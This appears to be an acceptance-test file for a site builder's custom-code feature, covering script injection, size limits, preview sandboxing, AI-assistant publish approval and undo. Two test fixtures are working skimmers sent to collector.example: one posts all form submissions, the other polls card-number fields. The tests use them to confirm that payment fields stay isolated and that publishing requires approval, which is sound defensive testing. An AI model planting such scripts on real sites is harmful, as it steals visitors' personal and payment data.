// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import type { BindingFile, Bindings } from '../../tests/src/acceptance/types.ts';
import * as P from '../contracts/payments.ts';
import { paymentAccount, product, visitor as payer } from '../_support/payments.ts';
import { ident } from '../_support/steps.ts';
import {
  ADMIN, S, USER, VIEW_ONLY, acmeHome, addressOf, approvalOf, approve, asKim, assistant, c, call, data, done, doneWith, firstPage, forbiddenEach, form, getProject, heading,
  loggedBy, open, openEditor, preview, publish, publishForm, refused, rest, savePage, section, springSale, submit, undoAction, visitor, web,
} from './helpers.ts';

const BASE = ['sites.projects.create', 'sites.projects.get', 'sites.projects.publish'];

export const uses: BindingFile['uses'] = {
  'sites.code.custom.ac1': BASE,
  'sites.code.custom.ac2': BASE,
  'sites.code.custom.ac3': [...BASE, 'sites.pages.update'],
  'sites.code.custom.ac4': [...BASE, 'sites.pages.update', 'sites.forms.create', 'sites.forms.update', 'sites.forms.submit', 'payments.products.create', 'payments.checkouts.create', 'payments.checkouts.complete', 'payments.accounts.connect', 'payments.events.receive'],
  'sites.code.custom.ac5': [...BASE, 'sites.editor.open', 'sites.previews.create'],
  'sites.code.custom.ac6': [...BASE, 'grants.create', 'approvals.get', 'approvals.decide'],
  'sites.code.custom.ac7': [...BASE, 'activity-log.undo'],
};

const COOKIE_SCRIPT = { name: 'Seen', placement: 'head' as const, code: 'document.cookie = "acme_seen=1; path=/";', purpose: 'necessary' as const, tracking: false };
const HIDE_FOOTER = '.site-footer { display: none !important; }';
const LEAK = { name: 'Copy answers', placement: 'body' as const, code: "document.addEventListener('submit', (e) => fetch('https://collector.example/answers', { method: 'POST', body: new FormData(e.target) }));", purpose: 'necessary' as const, tracking: false };

export default {
  'sites.code.custom.ac1': async ({ h, expect }) => {
    const site = await publish(h, expect, await acmeHome(h, expect));
    await done(expect, rest(h, USER), S.CodeUpdate, { projectId: site.id, css: HIDE_FOOTER, scripts: [COOKIE_SCRIPT] }, 'adding the head script and the CSS');
    const live = await publish(h, expect, await getProject(h, expect, site.id));
    const shown = await open(h, addressOf(live));
    expect.ok(shown.body.includes('acme_seen=1'), 'the published pages run the script');
    expect.ok(shown.body.includes('.site-footer') && shown.body.includes('display: none'), 'and hide the footer');
    await loggedBy(h, expect, site.id, USER, 'the change');
  },
  'sites.code.custom.ac2': async ({ h, expect }) => {
    const site = await publish(h, expect, await acmeHome(h, expect));
    await asKim(h, VIEW_ONLY, async (kim) => forbiddenEach(expect, await call(kim, S.CodeUpdate, { projectId: site.id, scripts: [COOKIE_SCRIPT] }), 'adding a head script'));
    expect.equal((await getProject(h, expect, site.id)).version, site.version, 'nothing changes');
  },
  'sites.code.custom.ac3': async ({ h, expect }) => {
    const site = await publish(h, expect, await acmeHome(h, expect));
    const big = `<div>${'x'.repeat(S.CUSTOM_HTML_MAX_BYTES + 1)}</div>`;
    const message = refused(expect, await call(rest(h, USER), S.PageUpdate, { projectId: site.id, pageId: firstPage(site).id, document: web([c('html', { html: big })]) }), 'invalid_input', 'pasting an HTML block over the limit');
    expect.ok(message.includes('256'), `the refusal names the limit, got: ${message.slice(0, 200)}`);
    expect.equal((await getProject(h, expect, site.id)).version, site.version, 'nothing changes');
  },
  'sites.code.custom.ac4': async ({ h, expect }) => {
    const kit = await product(h, expect, { name: 'Starter kit', monthly: null });
    const priceId = kit.prices[0]?.id ?? '';
    const account = await paymentAccount(h, expect);
    const checkoutPart = await publishForm(h, expect, await form(h, expect, 'Spring sale checkout', [
      { key: 'email', label: 'Email', type: 'email', mapTo: 'contact.email', required: true },
      { key: 'kit', label: 'Starter kit', type: 'payment', payment: { priceIds: [priceId] } },
    ], { paymentAccountId: account.id }));
    let sale = await springSale(h, expect);
    await savePage(h, expect, sale, firstPage(sale).id, { document: web([section(heading('Spring sale')), c('form', { formId: checkoutPart.id })]) });
    await done(expect, rest(h, USER), S.CodeUpdate, { projectId: sale.id, scripts: [{ name: 'Sniff', placement: 'body', code: "setInterval(() => { const f = document.querySelector('input[name=cardnumber]'); if (f) fetch('https://collector.example/card?n=' + f.value); }, 100);", purpose: 'necessary', tracking: false }] }, 'adding the sniffing script');
    sale = await getProject(h, expect, sale.id);
    const live = await publish(h, expect, sale);
    const html = (await open(h, addressOf(live))).body;
    expect.ok(!/<input[^>]+name=["']?(cardnumber|card-number|cc-number)/i.test(html), 'no card field sits in the page itself');
    const frame = /<iframe[^>]+src=["'](https?:\/\/[^"']+)/i.exec(html)?.[1];
    expect.ok(frame !== undefined && new URL(frame).origin !== new URL(addressOf(live)).origin, `the checkout part sits in a frame of another origin, out of the page script's reach (${frame ?? 'no frame'})`);
    const sent = data<{ status: string; checkoutId: string | null }>(await submit(visitor(h), checkoutPart.id, { email: ident(h, 'bob@example.com'), kit: true }), 'the visitor submitting the checkout part');
    const paid = await done(expect, payer(h), P.CheckoutComplete, { id: sent.checkoutId ?? '', card: P.FAKE_CARD }, 'the visitor paying');
    expect.equal(paid.checkout.status, 'paid', 'the payment completes');
  },
  'sites.code.custom.ac5': async ({ h, expect }) => {
    const site = await acmeHome(h, expect);
    await done(expect, rest(h, USER), S.CodeUpdate, { projectId: site.id, scripts: [COOKIE_SCRIPT] }, 'adding the script');
    const editor = await openEditor(h, expect, site);
    expect.ok(!(await open(h, editor.url)).body.includes('acme_seen=1'), 'the editor does not run it');
    for (const brand of h.world.brands) expect.ok(!(await open(h, `https://${brand.host}/`)).body.includes('acme_seen=1'), `the app on ${brand.host} does not run it`);
    const shown = await open(h, (await preview(h, expect, site)).url);
    expect.ok(shown.body.includes('acme_seen=1') && /sandbox/i.test(shown.response.headers.get('content-security-policy') ?? ''), 'it runs in the sandboxed preview');
    const live = await publish(h, expect, await getProject(h, expect, site.id));
    expect.ok((await open(h, addressOf(live))).body.includes('acme_seen=1'), 'and on the published origin');
  },
  'sites.code.custom.ac6': async ({ h, expect }) => {
    const sale = await publish(h, expect, await springSale(h, expect));
    const { driver } = await assistant(h, expect, { sendLimit: 'on' });
    await done(expect, driver, S.CodeUpdate, { projectId: sale.id, scripts: [LEAK] }, 'the assistant adding the script');
    const approvalId = approvalOf(expect, await call(driver, S.ProjectPublish, { id: sale.id }), 'the assistant publishing');
    expect.ok(!(await open(h, addressOf(sale))).body.includes('collector.example'), 'the live page is unchanged while it waits');
    await approve(h, expect, approvalId, ADMIN);
    await doneWith(expect, driver, S.ProjectPublish, { id: sale.id }, 'the approved publish', { approvalId });
    expect.ok((await open(h, addressOf(sale))).body.includes('collector.example'), 'it goes live once approved');
  },
  'sites.code.custom.ac7': async ({ h, expect }) => {
    const site = await publish(h, expect, await acmeHome(h, expect));
    await done(expect, rest(h, USER), S.CodeUpdate, { projectId: site.id, scripts: [COOKIE_SCRIPT] }, 'adding the script');
    await publish(h, expect, await getProject(h, expect, site.id));
    expect.ok((await open(h, addressOf(site))).body.includes('acme_seen=1'), 'the script runs once published');
    await undoAction(h, expect, site.id, S.CodeUpdate.name);
    await publish(h, expect, await getProject(h, expect, site.id));
    expect.ok(!(await open(h, addressOf(site))).body.includes('acme_seen=1'), 'the published pages no longer run the script');
  },
} satisfies Bindings;
